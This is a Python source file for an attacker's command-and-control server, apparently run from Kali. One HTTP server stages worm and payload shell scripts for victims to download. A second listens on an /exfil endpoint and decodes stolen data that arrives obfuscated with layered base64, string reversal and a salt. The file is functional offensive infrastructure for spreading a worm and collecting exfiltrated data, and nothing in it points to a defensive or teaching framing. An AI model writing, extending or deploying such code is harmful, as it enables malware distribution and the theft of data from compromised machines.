import socket
import threading
import json
import base64
import datetime
import os
from http.server import BaseHTTPRequestHandler, HTTPServer

# --- CONFIGURATION ---
HOST = "0.0.0.0"
C2_PORT = 4445        # For Incoming Logs/Exfil
STAGING_PORT = 8080   # For File Downloads (worm.sh, payload.sh)

# --- DECODING ENGINE ---
def universal_decoder(encoded_data):
    try:
        step1 = base64.b64decode(encoded_data.strip()).decode('utf-8')
        step2 = step1[::-1]
        step3 = base64.b64decode(step2).decode('utf-8')
        return step3.replace("SALT_", "")
    except Exception:
        return encoded_data

# --- UNIFIED STAGING HANDLER (Serves multiple files) ---
class StagingHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        # Clean the path to get the filename (e.g., /worm.sh -> worm.sh)
        filename = self.path.lstrip('/')
        
        if os.path.exists(filename):
            self.send_response(200)
            self.send_header('Content-type', 'text/x-sh')
            self.end_headers()
            with open(filename, 'rb') as f:
                self.wfile.write(f.read())
            print(f"[+] [STAGING] {self.client_address[0]} downloaded {filename}")
        else:
            self.send_error(404, f"File {filename} Not Found")

    def log_message(self, format, *args): return

# --- C2 HANDLER (Handles POST /exfil) ---
class C2Handler(BaseHTTPRequestHandler):
   def do_POST(self):
        if self.path == '/exfil':
            content_length = int(self.headers.get('Content-Length', 0))
            post_data = self.rfile.read(content_length)
            try:
                payload = json.loads(post_data.decode('utf-8'))
                category = payload.get("category", "UNKNOWN")
                raw_data = payload.get("data", "")
                
                # Check if it's a log or data that needs decoding
                if category == "WORM_LOG":
                    decoded_output = raw_data
                else:
                    decoded_output = universal_decoder(raw_data)

                # Printing the log to your console
                print(f"[*] [{datetime.datetime.now().strftime('%H:%M:%S')}] {category}: {decoded_output}")

                self.send_response(200)
                self.end_headers()
            except Exception as e:
                print(f"[!] Error processing POST: {e}")
                self.send_error(500)

def log_message(self, format, *args): return

def run_server(handler_class, port):
    server = HTTPServer((HOST, port), handler_class)
    server.serve_forever()

if __name__ == "__main__":
    print(f"--- WLWJ CENTRAL COMMAND (Kali) ---")
    print(f"[*] Staging active on port {STAGING_PORT} (Serving: worm.sh, payload.sh)")
    print(f"[*] C2 active on port {C2_PORT} (Listening for Exfil)")

    # Start Staging Thread
    threading.Thread(target=run_server, args=(StagingHandler, STAGING_PORT), daemon=True).start()
    
    # Start C2 Thread
    try:
        run_server(C2Handler, C2_PORT)
    except KeyboardInterrupt:
        print("\n[!] Shutting down...")
